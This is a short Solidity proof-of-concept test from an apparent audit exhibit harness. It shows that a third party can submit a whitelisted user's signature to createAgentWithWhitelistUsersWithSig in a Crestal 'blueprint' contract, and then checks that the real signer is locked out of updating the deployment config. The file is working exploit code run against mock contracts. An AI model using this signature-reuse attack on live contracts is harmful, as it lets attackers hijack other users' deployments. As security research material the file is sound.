// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_293_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);
        blueprint.addWhitelistAddress(signer);

        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(address(0xBEEF));
        bytes32 requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            projectId, proposal, workerAddress, url, 1, sig
        );

        vm.prank(signer);
        bool ok;
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, requestID, "newconfig") {
            ok = true;
        } catch {
            ok = false;
        }
        assertFalse(ok, "update succeeded - deploymentOwners was set, no vulnerability");
    }
}
